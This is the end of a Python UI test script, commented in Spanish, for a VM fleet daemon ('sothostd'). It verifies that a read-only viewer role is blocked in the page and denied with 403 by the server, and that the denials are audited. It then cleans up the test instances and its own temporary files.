        check("Fase 7 · y no puede guardar un snapshot desde la pagina", c.js("document.getElementById('snap-save').disabled") is True)
        check("Fase 7 · la consola le dice que es de solo lectura porque el teclado es del rol admin", "admin" in c.js("document.getElementById('console-flag').textContent"), c.js("document.getElementById('console-flag').textContent"))
        # aunque se saltee la pagina: el SERVIDOR niega (un `fetch` con el token de la propia pagina)
        for m, path in (("POST", "/api/v1/vm/kill"), ("POST", "/api/v1/vm/reset"), ("GET", "/api/v1/audit")):
            r = c.js(f"fetch('{path}', {{method: '{m}', headers: {{'X-CSRF-Token': document.querySelector('meta[name=csrf-token]').content}}}}).then(r => r.status)")
            check(f"Fase 7 · el lector, saltando la pagina con un fetch: {m} {path} → 403", r == 403, r)
        # Fase 8: el lector VE la flota pero no puede lanzar, clonar, matar ni destruir (y el servidor lo niega aunque se salte la pagina)
        check("Fase 8 · el lector ve el panel de la flota con la instancia por defecto",
              wait_for(lambda: not c.js("document.getElementById('fleet-panel').hidden") and "lab-01" in c.js("document.getElementById('fleet-table').innerText"), 20))
        check("Fase 8 · pero Lanzar y Clonar estan deshabilitados para el",
              c.js("document.getElementById('launch-go').disabled && document.getElementById('clone-go').disabled") is True)
        check("Fase 8 · y ningun boton de las filas esta habilitado", c.js("[...document.querySelectorAll('#fleet-table button')].every(b => b.disabled)") is True)
        for m, path, body in (("POST", "/api/v1/fleet/launch", '{"template":"decoy-debian","count":1}'), ("POST", "/api/v1/instances/lab-01/clone", '{"name":"x-clon"}'), ("DELETE", "/api/v1/instances/lab-01", '{"confirm":"lab-01"}')):
            r = c.js(f"fetch('{path}', {{method: '{m}', body: '{body}', headers: {{'Content-Type': 'application/json', 'X-CSRF-Token': document.querySelector('meta[name=csrf-token]').content}}}}).then(r => r.status)")
            check(f"Fase 8 · el lector, saltando la pagina con un fetch: {m} {path} → 403", r == 403, r)
        check("Fase 7 · la auditoria muestra que quedo constancia a nombre de gate-viewer", any(e["actor"] == "gate-viewer" and e["op"] == "auth.denied" for e in d.api_as("gate-admin").call("GET", "/api/v1/audit?limit=100")[1]["entries"]))
        vb.close()
        bridge.close()
    finally:
        ch.terminate()
        try:
            ch.wait(timeout=10)
        except subprocess.TimeoutExpired:
            ch.kill()
        api.call("POST", "/api/v1/vm/kill")
        try:                                      # las instancias de la flota que la prueba haya dejado vivas (el daemon no mata a las VM al salir)
            for i in api.call("GET", "/api/v1/fleet")[1]["instances"]:
                if i["state"] in ("running", "paused", "unresponsive"):
                    api.call("POST", f"/api/v1/instances/{i['name']}/vm/kill")
        except Exception:
            pass
        time.sleep(1)
        d.stop()
        subprocess.run(["rm", "-rf", state, f"{state}.toml", f"{state}.log", cdir])

    print("=== SOTHOSTD UI: " + ("PASS" if not FAILS else f"FAIL ({len(FAILS)}): " + "; ".join(FAILS)) + " ===")
    sys.exit(1 if FAILS else 0)


if __name__ == "__main__":
    main()
